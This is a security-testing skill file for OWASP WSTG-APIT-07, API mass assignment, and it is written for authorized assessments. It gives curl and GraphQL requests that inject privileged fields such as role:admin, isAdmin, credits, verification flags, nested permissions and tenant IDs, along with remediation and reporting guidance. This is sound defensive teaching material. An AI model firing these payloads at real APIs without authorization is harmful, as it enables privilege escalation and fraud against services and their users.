---
name: api-mass-assignment
description: "Testing for API Mass Assignment (WSTG-APIT-07): attack surface, manual and automated testing, response analysis, verification, false positives and remediation. Use during authorized web application security assessments."
---

# API Mass Assignment

> Part of **[16 API Testing](../SKILL.md)**. Authorized testing only — read the [rules of engagement](../../../CLAUDE.md) first.

## 1. Objective

- Identify API endpoints that accept structured input (JSON, XML, form-encoded) for object creation or modification.
- Determine which object properties can be set through client-supplied data by comparing API responses across methods.
- Confirm whether privileged or internal-only properties are accepted through REST-specific vectors (PUT vs PATCH, nested JSON, content-type switching).
- Test GraphQL mutations for field-level authorization bypass.

## 2. WSTG References

- **WSTG (latest):** WSTG-APIT-07 — https://wstg.owasp.org/latest/16-API_Testing/07-Mass_Assignment/
- **WSTG 4.2:** No direct equivalent — introduced after WSTG 4.2.
- **Checklist:** [master WSTG checklist](../../../checklists/wstg-checklist.md)
- **4.2 ID map:** [dev ↔ 4.2 mapping](../../../references/wstg-4.2-mapping.md)
- **Report template:** [vulnerability finding](../../../templates/finding.md)

## 3. Technical Background

Mass assignment (also called auto-binding) occurs when an API binds client-supplied data directly to internal objects without filtering which properties a caller may set. An attacker adds unexpected fields (such as `role`, `isAdmin`, or `balance`) to a request, and the server-side framework writes them to the data model.

For general mass assignment testing methodology, including framework-specific patterns (Spring, Laravel, ASP.NET), black-box detection techniques, and sensitive attribute wordlists, see [Mass Assignment (WSTG-INJT-16)](https://wstg.owasp.org/latest/16-API_Testing/11-Injection/16-Mass_Assignment/). This article covers mass assignment testing specific to API contexts: REST method behavior differences, JSON body manipulation, nested object injection, content-type switching, and GraphQL mutation mass assignment. It also complements the brief mass assignment check in [Excessive Data Exposure](https://wstg.owasp.org/latest/16-API_Testing/03-Excessive_Data_Exposure/). It corresponds to OWASP API Security Top 10 [API3:2023 Broken Object Property Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/).

## 4. Attack Surface

- REST/GraphQL/gRPC endpoints, their objects, functions, and the documentation/schema that describes them.
- Object- and function-level authorization, mass assignment, rate limits, and webhooks.
- Versioned/undocumented endpoints and verbose data in responses.

## 5. Prerequisites

- API docs or schema (OpenAPI/GraphQL introspection), tokens for two privilege levels, and a proxy.
- `curl`, `httpx`, and API-aware tooling (Postman, GraphQL clients).

## 6. Testing Methodology

1. Confirm scope and authorization (see the rules of engagement).
2. Map the attack surface for this test (§4).
3. Test manually, one variable at a time (§7).
4. Extend coverage with tooling (§8).
5. Verify and remove false positives (§11–12).
6. Assess impact and report with evidence (§15).

## 7. Manual Testing

### Identify Writable Properties by Comparing GET Responses with Write Endpoint Documentation

Retrieve an object through a GET request and note every field. Then compare with what the API documentation says the corresponding write endpoint accepts:

```bash
curl -s -H "Authorization: Bearer <TOKEN>" \
  https://api.example.com/v1/users/me | python3 -m json.tool
```

Example response:

```json
{
  "id": 42,
  "name": "Test User",
  "email": "test@example.com",
  "role": "user",
  "isAdmin": false,
  "verified": true,
  "credits": 0,
  "createdAt": "2025-01-15T10:00:00Z",
  "updatedAt": "2025-06-01T12:00:00Z"
}
```

Fields like `role`, `isAdmin`, `verified`, `credits`, `createdAt`, and `updatedAt` should not be writable by a regular user. Any field present in a GET response but absent from API documentation for the write endpoint is a candidate for mass assignment testing.

### Compare PUT and PATCH Behavior

REST APIs often treat PUT as full replacement and PATCH as partial update, with different validation logic on each path. This is an API-specific vector because HTML forms can only send GET and POST, so the PUT and PATCH code paths are reachable only through direct API calls.

A PUT may replace the whole object, so a body with only some fields can reset the rest on the tester's account. Use a dedicated test account, and build each PUT body from the full GET response (see the previous step) so that only the field under test is added or changed.

First, establish a baseline by sending a valid PUT with all required fields but without extra properties:

```bash
# Baseline PUT: all required fields, no injection
curl -s -X PUT -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{"name":"Test","email":"test@example.com"}' \
  https://api.example.com/v1/users/me
```

(Add every other required field from the GET response to the body.) Record the response status. Then add a privileged field to the same PUT body:

```bash
# PUT with injected field
curl -s -X PUT -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{"name":"Test","email":"test@example.com","role":"admin"}' \
  https://api.example.com/v1/users/me
```

Compare the two PUT responses:

- Baseline succeeds, injected version returns `400 Bad Request`: the API rejects the extra field on PUT.
- Both return `400`: the body is probably incomplete (missing required fields), so fix the baseline before drawing any conclusion.
- Both return `200`: the extra field was either applied or silently ignored. Fetch the object with a GET and check whether `role` changed before moving on.

Then test the same field with PATCH:

```bash
# PATCH with injected field
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{"role":"admin"}' \
  https://api.example.com/v1/users/me
```

A `200 OK` on PATCH when PUT rejects the same field suggests inconsistent input filtering between methods, but a `200` alone is not proof, because many frameworks silently drop unknown fields. The follow-up GET showing the changed value is what confirms a finding. Test each privileged field with both methods:

```bash
# Boolean privilege escalation via PATCH
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{"isAdmin": true}' \
  https://api.example.com/v1/users/me

# Credit manipulation via PATCH
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{"credits": 999999}' \
  https://api.example.com/v1/users/me

# Email verification bypass via PATCH
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{"verified": true, "emailVerified": true}' \
  https://api.example.com/v1/users/me
```

Fetch the object after each test (PUT and PATCH) to verify whether the field changed:

```bash
curl -s -H "Authorization: Bearer <TOKEN>" \
  https://api.example.com/v1/users/me | python3 -m json.tool
```

### Test Mass Assignment During Object Creation

For testing mass assignment during object creation (registration, resource provisioning), including the `isAdmin` pattern, see [WSTG-INJT-16](https://wstg.owasp.org/latest/16-API_Testing/11-Injection/16-Mass_Assignment/). When testing API endpoints, use JSON bodies and include fields discovered in the [identification step](#identify-writable-properties-by-comparing-get-responses-with-write-endpoint-documentation).

### Test Nested Object Property Injection

APIs that accept JSON bodies make nested object injection straightforward. While form-encoded bracket syntax (such as `user[profile][permissions]`) can also target nested properties (see [WSTG-INJT-16](https://wstg.owasp.org/latest/16-API_Testing/11-Injection/16-Mass_Assignment/)), JSON bodies allow arbitrarily deep nesting without relying on framework-specific parameter binding conventions:

```bash
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{
    "profile": {
      "name": "Test",
      "permissions": {
        "canDelete": true,
        "canAdmin": true
      }
    }
  }' \
  https://api.example.com/v1/users/me
```

Also test with dot notation if the API supports flattened field paths:

```bash
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{
    "profile.permissions.canAdmin": true
  }' \
  https://api.example.com/v1/users/me
```

Test relationship injection through nested objects. Use a second organization or tenant that the tester owns, never a real customer's, because a successful request moves the test account into it:

```bash
# Inject organization or tenant references
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{
    "organization": {"id": "second-test-org-id"},
    "tenantId": "second-test-tenant"
  }' \
  https://api.example.com/v1/users/me
```

### Test Array Property Manipulation

If a user object has array properties (such as `groups` or `permissions`), test whether you can overwrite them:

```bash
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{
    "groups": ["users", "admins", "superadmins"]
  }' \
  https://api.example.com/v1/users/me
```

If the API back end uses a NoSQL database such as MongoDB, operators like `$push` passed in a JSON body may be interpreted as database commands. This is NoSQL operator injection, not mass assignment. See [NoSQL Injection](https://wstg.owasp.org/latest/16-API_Testing/11-Injection/02-NoSQL_Injection/) for those tests.

### Test Content-Type Manipulation

Different content types may trigger different parsing and binding paths in the framework. If the API expects JSON, test with alternative content types using the same HTTP method established in earlier tests:

```bash
# JSON (expected)
curl -s -X PATCH -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{"name":"Test","role":"admin"}' \
  https://api.example.com/v1/users/me

# Form-encoded (unexpected - may bypass JSON-specific validation)
curl -s -X PATCH -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Authorization: Bearer <TOKEN>" \
  -d "name=Test&role=admin" \
  https://api.example.com/v1/users/me

# XML (if supported - may bypass JSON allowlist)
curl -s -X PATCH -H "Content-Type: application/xml" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '<user><name>Test</name><role>admin</role></user>' \
  https://api.example.com/v1/users/me
```

Some frameworks bind form-encoded data through a separate code path that may not apply the same property allowlist as the JSON parser.

### Test GraphQL Mutation Mass Assignment

GraphQL APIs may expose writable fields in mutations that are not visible in queries. This is API-specific because tools such as Hasura, PostGraphile and Prisma generate input types from database models, so the input type often mirrors every column, including privileged ones such as `role` or `isAdmin`.

#### 1. Inspect Input Types via Introspection

Read the input type name from the mutation's arguments rather than assuming it (`UpdateUserInput` is used below as an example):

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{"query":"{ __type(name: \"UpdateUserInput\") { inputFields { name type { name kind ofType { name kind } } } } }"}' \
  https://api.example.com/graphql
```

Compare the `inputFields` of the mutation input type with the fields returned by the corresponding query. Fields present in the input type but not intended for user modification are mass assignment candidates.

#### 2. Inject Privileged Fields in Mutations

GraphQL validation rejects input fields that are not declared in the input type, so this works only for fields found in step 1 (or when the argument is a JSON scalar). Do not record the validation error as a result. If the field is an enum, write it as an enum value (`role: ADMIN`) instead of a string.

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{
    "query": "mutation { updateUser(input: { name: \"Test\", role: \"admin\" }) { id name role } }"
  }' \
  https://api.example.com/graphql
```

#### 3. Test with Variables

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{
    "query": "mutation UpdateUser($input: UpdateUserInput!) { updateUser(input: $input) { id role isAdmin } }",
    "variables": {
      "input": {
        "name": "Test",
        "role": "admin",
        "isAdmin": true,
        "verified": true
      }
    }
  }' \
  https://api.example.com/graphql
```

Insecure behavior: the mutation accepts and persists the injected fields.

## 8. Automated Testing

- [ZAP](https://www.zaproxy.org/) and [Burp Suite](https://portswigger.net/burp) - Intercept write requests and resend them with added or changed properties.
- [Param Miner](https://github.com/PortSwigger/param-miner) - Burp extension that guesses hidden parameters, which can reveal properties that the documentation and responses do not show.
- [Arjun](https://github.com/s0md3v/Arjun) - Discovers hidden HTTP parameters, including in JSON request bodies.

Supporting tools for this area: Burp, `ffuf` (ID/endpoint enumeration), GraphQL tools (introspection, `graphw00f`), `nuclei`.

## 9. Practical Examples

Concrete requests, responses and payloads are shown inline in the Manual Testing section above.

## 10. Response Analysis

- Check whether the API returns more objects/fields than the role should see (BOLA/excessive data).
- Compare authorized vs unauthorized calls object by object and function by function.

## 11. Vulnerability Verification

- Replay a call with another user's/role's token and show the object or action it should not reach.
- For mass assignment, show a privileged field accepted from the client.

## 12. False Positives

- Data the token is entitled to is not excessive exposure.
- A 200 with filtered/empty data is not broken authorization.

## 13. Common Mistakes

- Enumerating object IDs destructively or at high volume against production.
- Ignoring GraphQL introspection/aliasing and testing only REST.

## 14. Remediation

- Use an explicit allowlist of properties that each endpoint accepts. Deny anything not on the list.
- Separate the data transfer object (DTO) from the internal model so that client-supplied data never binds directly to privileged fields.
- Apply the same input filtering to all HTTP methods (PUT, PATCH, POST) and all content types the API accepts.
- For GraphQL, define strict input types that exclude sensitive fields rather than mirroring the output type.
- Validate nested object and array properties with the same rigor as top-level fields.
- Write integration tests that verify rejected properties remain unchanged after an update request.
- For general mass assignment prevention patterns, see [WSTG-INJT-16](https://wstg.owasp.org/latest/16-API_Testing/11-Injection/16-Mass_Assignment/) and the [OWASP Mass Assignment Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html).

## 15. Reporting

- **Suggested title:** API Mass Assignment in `<endpoint / parameter>`
- **Severity:** BOLA/BFLA and mass assignment are frequently High-Critical (OWASP API Top 10).
- **Evidence:** the request/response or tool output that proves the issue, exact steps to reproduce, affected URLs/parameters, and demonstrated impact.
- **Mappings:** WSTG-APIT-07; add CWE and OWASP Top 10 where applicable.
- Use the [vulnerability finding template](../../../templates/finding.md).

## 16. Further Reading

- WSTG page: https://wstg.owasp.org/latest/16-API_Testing/07-Mass_Assignment/
- [OWASP API Security Top 10 - API3:2023 Broken Object Property Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/)
- [OWASP Mass Assignment Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)
- [CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes](https://cwe.mitre.org/data/definitions/915.html)
- [CWE-284: Improper Access Control](https://cwe.mitre.org/data/definitions/284.html)

**Related test cases:**

- [Mass Assignment (WSTG-INJT-16)](https://wstg.owasp.org/latest/16-API_Testing/11-Injection/16-Mass_Assignment/)
- [Excessive Data Exposure](https://wstg.owasp.org/latest/16-API_Testing/03-Excessive_Data_Exposure/)
- [NoSQL Injection](https://wstg.owasp.org/latest/16-API_Testing/11-Injection/02-NoSQL_Injection/)
